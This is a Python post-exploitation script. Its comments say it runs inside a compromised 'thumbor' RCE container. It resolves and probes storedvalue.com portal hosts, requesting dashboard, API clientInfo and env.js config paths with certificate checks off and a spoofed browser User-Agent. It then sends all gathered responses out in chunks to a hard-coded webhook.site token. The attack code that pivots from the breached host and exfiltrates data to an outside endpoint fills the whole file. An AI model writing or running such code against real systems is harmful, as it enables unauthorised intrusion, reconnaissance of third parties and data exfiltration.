#!/usr/bin/env python3
# Runs INSIDE the thumbor.wb RCE container (egress 52.48.250.174)
# Probes SVS portal.storedvalue.com and wbicert.storedvalue.com.
# Prints a compact JSON summary to stdout (captured via barcode) and posts full detail to webhook.site.
import socket, ssl, json, sys, time, urllib.request

TOKEN = '39a435ff-0de2-4124-918e-6e7809f96799'
TAG = sys.argv[1] if len(sys.argv) > 1 else 'probe28855a'
WH = 'https://webhook.site/' + TOKEN

def post(obj):
    s = json.dumps(obj, ensure_ascii=False, default=str)
    for i in range(0, len(s), 5000):
        chunk = s[i:i+5000]
        u = WH + '?t=%s&i=%d' % (TAG, i)
        try:
            req = urllib.request.Request(u, data=chunk.encode(), method='POST')
            urllib.request.urlopen(req, timeout=25).read()
        except Exception as e:
            print('POSTERR', repr(e)[:120], file=sys.stderr)
        time.sleep(0.1)

def dns(host):
    try:
        infos = socket.getaddrinfo(host, 443)
        return sorted(set(i[4][0] for i in infos))
    except Exception as e:
        return 'ERR %s: %s' % (type(e).__name__, e)

def http(host, path, port=443, method='GET', body=None, headers=None, timeout=12, tls=True):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        s = socket.create_connection((host, port), timeout=timeout)
    except Exception as e:
        return {'err': 'connect: %s: %s' % (type(e).__name__, str(e)[:120])}
    try:
        if tls:
            ss = ctx.wrap_socket(s, server_hostname=host)
        else:
            ss = s
    except Exception as e:
        try: s.close()
        except Exception: pass
        return {'err': 'tls: %s: %s' % (type(e).__name__, str(e)[:120])}
    try:
        req = '%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Language: en-US,en;q=0.9\r\nConnection: close\r\n' % (method, path, host)
        if headers:
            for k, v in headers.items():
                req += '%s: %s\r\n' % (k, v)
        if body is not None:
            if isinstance(body, str):
                body = body.encode()
            req += 'Content-Length: %d\r\n' % len(body)
        req += '\r\n'
        ss.sendall(req.encode() + (body or b''))
        data = b''
        while True:
            try:
                ch = ss.recv(65536)
            except Exception:
                break
            if not ch:
                break
            data += ch
            if len(data) > 300000:
                break
        try: ss.close()
        except Exception: pass
        head, _, bd = data.partition(b'\r\n\r\n')
        return {'status': head.split(b'\r\n', 1)[0].decode('latin1') if head else 'EMPTY',
                'hdr': head.decode('latin1')[:1500],
                'len': len(bd),
                'body': bd[:3000].decode('latin1', 'replace')}
    except Exception as e:
        try: ss.close()
        except Exception: pass
        return {'err': 'req: %s: %s' % (type(e).__name__, str(e)[:120])}

TESTS = ['/', '/webclient/Dashboard.xhtml', '/webclient/', '/wbir/api/clientInfo/currys',
         '/wbir/api/clientInfo/dxcrg', '/wbir/api/clientInfo/DXCRGWEB', '/wbir/config/env.js', '/robots.txt']

def main():
    out = {'ts': time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())}
    try:
        out['egress'] = urllib.request.urlopen('http://checkip.amazonaws.com', timeout=10).read().decode().strip()
    except Exception as e:
        out['egress'] = 'ERR ' + repr(e)[:100]

    hosts = ['portal.storedvalue.com', 'wbicert.storedvalue.com', 'wbiprod.storedvalue.com']
    out['dns'] = {h: dns(h) for h in hosts}
    print('EGRESS', out['egress'])
    print('DNS', json.dumps(out['dns']))

    for h in ['portal.storedvalue.com', 'wbicert.storedvalue.com']:
        r = {}
        r['http80_/'] = http(h, '/', port=80, tls=False, timeout=10)
        for p in TESTS:
            r['https443_' + p] = http(h, p, timeout=12)
        out[h] = r
        # compact print
        for k, v in r.items():
            if 'err' in v:
                print('C', h, k, 'ERR', v['err'])
            else:
                print('C', h, k, '|', v['status'], '| len=%d' % v['len'], '|', v['body'][:220].replace('\n', ' ').replace('\r', ' '))
        post({'host': h, 'part': r})
    post({'done': True, 'egress': out['egress'], 'dns': out['dns']})

if __name__ == '__main__':
    main()
